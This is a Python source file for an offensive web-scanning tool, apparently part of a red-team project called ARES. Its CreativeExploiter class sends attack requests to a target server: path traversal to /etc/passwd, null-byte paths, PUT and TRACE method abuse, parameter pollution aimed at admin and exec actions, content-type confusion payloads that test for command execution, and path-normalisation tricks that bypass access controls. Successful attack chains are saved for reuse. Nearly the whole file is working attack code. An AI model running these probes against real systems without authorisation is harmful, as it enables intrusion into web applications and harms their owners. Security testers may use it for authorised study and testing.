"""ARES Red Team - Creative Exploit Discovery
AI-driven exploit chaining that discovers novel attack paths by
combining techniques in ways not explicitly programmed.
Learns from successful captures to develop new strategies.
"""

from __future__ import annotations
import asyncio
import hashlib
import json
import os
import random
import re
import time
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

from tools.red.web_exploit import _http_request


@dataclass
class CreativeChain:
    """A novel attack chain discovered by creative exploration."""
    steps: list[dict] = field(default_factory=list)
    rce_achieved: bool = False
    technique: str = ""
    novelty_score: float = 0.0  # How different from known techniques

    def to_dict(self):
        return self.__dict__


class CreativeExploiter:
    """Discovers novel attack chains through creative combination of techniques."""

    def __init__(self):
        self.learned_chains: list[dict] = []
        self.chains_file = Path("data/learned_chains.json")
        self._load_chains()

    def _load_chains(self):
        if self.chains_file.exists():
            try:
                with open(self.chains_file) as f:
                    self.learned_chains = json.load(f).get("chains", [])
            except (json.JSONDecodeError, KeyError):
                pass

    def _save_chains(self):
        self.chains_file.parent.mkdir(parents=True, exist_ok=True)
        with open(self.chains_file, "w") as f:
            json.dump({"chains": self.learned_chains, "updated": time.time()}, f, indent=2)

    async def creative_scan(self, target: str, port: int = 80,
                             use_tls: bool = False) -> list[dict]:
        """Run creative exploit discovery techniques."""
        findings = []

        # Technique 1: Response Echo Exploitation
        # Send crafted input and see if it appears in OTHER endpoints
        echo_results = await self._echo_exploitation(target, port, use_tls)
        findings.extend(echo_results)

        # Technique 2: Error Message Mining
        # Trigger errors with various inputs and extract info from error messages
        error_results = await self._error_mining(target, port, use_tls)
        findings.extend(error_results)

        # Technique 3: Method Confusion
        # Try unexpected HTTP methods (PUT, DELETE, PATCH, OPTIONS)
        method_results = await self._method_confusion(target, port, use_tls)
        findings.extend(method_results)

        # Technique 4: Parameter Pollution
        # Send same parameter multiple times with different values
        pollution_results = await self._param_pollution(target, port, use_tls)
        findings.extend(pollution_results)

        # Technique 5: Content-Type Confusion
        # Send requests with unexpected content types
        ct_results = await self._content_type_confusion(target, port, use_tls)
        findings.extend(ct_results)

        # Technique 6: Path Manipulation
        # Try path normalization tricks
        path_results = await self._path_manipulation(target, port, use_tls)
        findings.extend(path_results)

        return findings

    async def _echo_exploitation(self, target: str, port: int,
                                   use_tls: bool = False) -> list[dict]:
        """Inject unique markers and check if they appear in other endpoints."""
        findings = []
        marker = f"ARES_{int(time.time()) % 99999}"

        # Inject marker via various params
        inject_paths = ["/", "/api", "/search", "/login", "/cgi-bin/gateway"]
        inject_params = ["q", "search", "name", "user", "input", "data", "value",
                        "module", "action", "callback", "redirect", "url"]

        for path in inject_paths:
            for param in inject_params[:5]:
                await _http_request(target, port, f"{path}?{param}={marker}",
                                   use_tls=use_tls, timeout=2)

        # Check if marker appears in other places (stored XSS, log injection, etc.)
        check_paths = ["/", "/admin", "/log", "/debug", "/status", "/error",
                      "/api/status", "/cgi-bin/gateway?module=status"]
        for path in check_paths:
            s, b, _ = await _http_request(target, port, path, use_tls=use_tls, timeout=2)
            if s == 200 and marker in b:
                findings.append({
                    "type": "echo_exploitation",
                    "title": f"Injected marker echoed at {path}",
                    "evidence": f"Marker {marker} found in response",
                    "severity": "high",
                    "rce_potential": True,
                })
        return findings

    async def _error_mining(self, target: str, port: int,
                              use_tls: bool = False) -> list[dict]:
        """Extract information from error messages."""
        findings = []

        # Trigger errors with various malformed inputs
        error_triggers = [
            ("?id=999999999", "large_id"),
            ("?id=-1", "negative_id"),
            ("?id=null", "null_id"),
            ("?id[]=1", "array_param"),
            ("?id=1&id=2&id=3", "multi_param"),
            ("/../../../../etc/passwd", "traversal"),
            ("/.json", "json_ext"),
            ("/.xml", "xml_ext"),
            ("/.bak", "bak_ext"),
            ("/~root", "tilde_user"),
            ("/;", "semicolon_path"),
            ("/%00", "null_byte_path"),
            ("/../../../", "triple_traversal"),
        ]

        base_paths = ["/", "/api", "/api/v1", "/cgi-bin/gateway"]
        for base in base_paths[:3]:
            for trigger, name in error_triggers:
                s, b, h = await _http_request(target, port, base + trigger,
                                               use_tls=use_tls, timeout=2)
                if s in (400, 500, 502, 503):
                    # Extract useful info from error
                    info = []
                    # Stack traces
                    if "Traceback" in b or "at line" in b or "stack trace" in b.lower():
                        info.append("Stack trace leaked")
                    # File paths
                    paths = re.findall(r'(/[a-zA-Z0-9_/.-]+\.\w+)', b)
                    if paths:
                        info.append(f"Paths: {paths[:3]}")
                    # Technology info
                    for tech in ["PHP", "Python", "Java", "Node", "Ruby", "Apache", "Nginx"]:
                        if tech.lower() in b.lower():
                            info.append(f"Tech: {tech}")
                    # Database errors
                    if any(w in b.lower() for w in ["sql", "mysql", "postgres", "sqlite", "oracle"]):
                        info.append("Database error leaked")

                    if info:
                        findings.append({
                            "type": "error_mining",
                            "title": f"Info leak via {name} at {base}",
                            "evidence": "; ".join(info),
                            "severity": "medium",
                        })
        return findings

    async def _method_confusion(self, target: str, port: int,
                                  use_tls: bool = False) -> list[dict]:
        """Try unexpected HTTP methods."""
        findings = []
        paths = ["/", "/api", "/admin", "/upload", "/cgi-bin/gateway"]

        for path in paths:
            for method in ["PUT", "DELETE", "PATCH", "OPTIONS", "TRACE"]:
                s, b, h = await _http_request(target, port, path, method=method,
                                               use_tls=use_tls, timeout=2)
                if method == "OPTIONS" and s == 200:
                    allow = h.get("allow", "")
                    if "PUT" in allow or "DELETE" in allow:
                        findings.append({
                            "type": "method_confusion",
                            "title": f"Dangerous methods allowed at {path}: {allow}",
                            "evidence": f"Allow: {allow}",
                            "severity": "high",
                            "rce_potential": "PUT" in allow,
                        })
                elif method == "TRACE" and s == 200 and "TRACE" in b:
                    findings.append({
                        "type": "method_confusion",
                        "title": f"TRACE method enabled at {path}",
                        "evidence": "HTTP TRACE reflects request - XST possible",
                        "severity": "medium",
                    })
                elif method == "PUT" and s in (200, 201, 204):
                    findings.append({
                        "type": "method_confusion",
                        "title": f"PUT method accepted at {path}",
                        "evidence": f"HTTP {s} on PUT - file upload possible",
                        "severity": "critical",
                        "rce_potential": True,
                    })
        return findings

    async def _param_pollution(self, target: str, port: int,
                                 use_tls: bool = False) -> list[dict]:
        """HTTP Parameter Pollution — send same param multiple times."""
        findings = []
        paths = ["/cgi-bin/gateway", "/api", "/search", "/login"]
        params = [
            # Second value overrides first in some frameworks
            ("module=status&module=admin", "double_module"),
            ("action=status&action=exec", "double_action"),
            ("key=invalid&key=admin", "double_key"),
            # Array injection
            ("module[]=admin&module[]=exec", "array_module"),
            # JSON in query string
            ('{"module":"admin","key":"test"}', "json_qs"),
        ]

        for path in paths[:2]:
            for param_str, name in params:
                s, b, _ = await _http_request(target, port, f"{path}?{param_str}",
                                               use_tls=use_tls, timeout=2)
                if s == 200 and len(b) > 20:
                    # Check if the second value was processed
                    if "admin" in b.lower() or "exec" in b.lower():
                        findings.append({
                            "type": "param_pollution",
                            "title": f"HPP bypass via {name} at {path}",
                            "evidence": b[:80],
                            "severity": "high",
                        })
        return findings

    async def _content_type_confusion(self, target: str, port: int,
                                        use_tls: bool = False) -> list[dict]:
        """Send unexpected Content-Types to trigger different parsing."""
        findings = []
        paths = ["/cgi-bin/gateway", "/api", "/login"]

        payloads = [
            ("application/json", '{"module":"admin","key":"test","op":"id"}'),
            ("application/xml", '<request><module>admin</module><op>id</op></request>'),
            ("multipart/form-data; boundary=----", '------\r\nContent-Disposition: form-data; name="module"\r\n\r\nadmin\r\n------\r\nContent-Disposition: form-data; name="op"\r\n\r\nid\r\n--------'),
            ("text/plain", 'module=admin&op=id'),
        ]

        for path in paths[:2]:
            for ct, body in payloads:
                s, b, _ = await _http_request(target, port, path, method="POST",
                                               body=body, use_tls=use_tls,
                                               headers={"Content-Type": ct}, timeout=2)
                if s == 200 and ("uid=" in b or "admin" in b.lower()):
                    findings.append({
                        "type": "content_type_confusion",
                        "title": f"Content-Type bypass: {ct} at {path}",
                        "evidence": b[:80],
                        "severity": "high",
                        "rce_potential": "uid=" in b,
                    })
        return findings

    async def _path_manipulation(self, target: str, port: int,
                                   use_tls: bool = False) -> list[dict]:
        """Path normalization tricks to bypass access controls."""
        findings = []

        # Get baseline for comparison
        s_base, b_base, _ = await _http_request(target, port, "/admin", use_tls=use_tls, timeout=2)

        tricks = [
            "/admin/.", "/admin/./", "/admin/..",
            "/Admin", "/ADMIN", "/aDmIn",
            "/admin%20", "/admin%09",
            "//admin", "///admin",
            "/admin;", "/admin;.css",
            "/admin/.randomfile",
            "/./admin", "/.//admin",
            "/admin..;/", "/admin/~",
            "/cgi-bin/gateway/admin",
            "/cgi-bin/gateway%00/admin",
        ]

        for trick in tricks:
            s, b, _ = await _http_request(target, port, trick, use_tls=use_tls, timeout=2)
            if s == 200 and s_base in (403, 401, 404):
                # Got 200 on a path that was previously blocked
                findings.append({
                    "type": "path_manipulation",
                    "title": f"Path bypass: {trick} (was {s_base}, now 200)",
                    "evidence": b[:80],
                    "severity": "high",
                    "rce_potential": False,
                })
        return findings

    def record_success(self, chain: dict):
        """Record a successful attack chain for future reference."""
        self.learned_chains.append({
            **chain,
            "timestamp": time.time(),
        })
        self._save_chains()
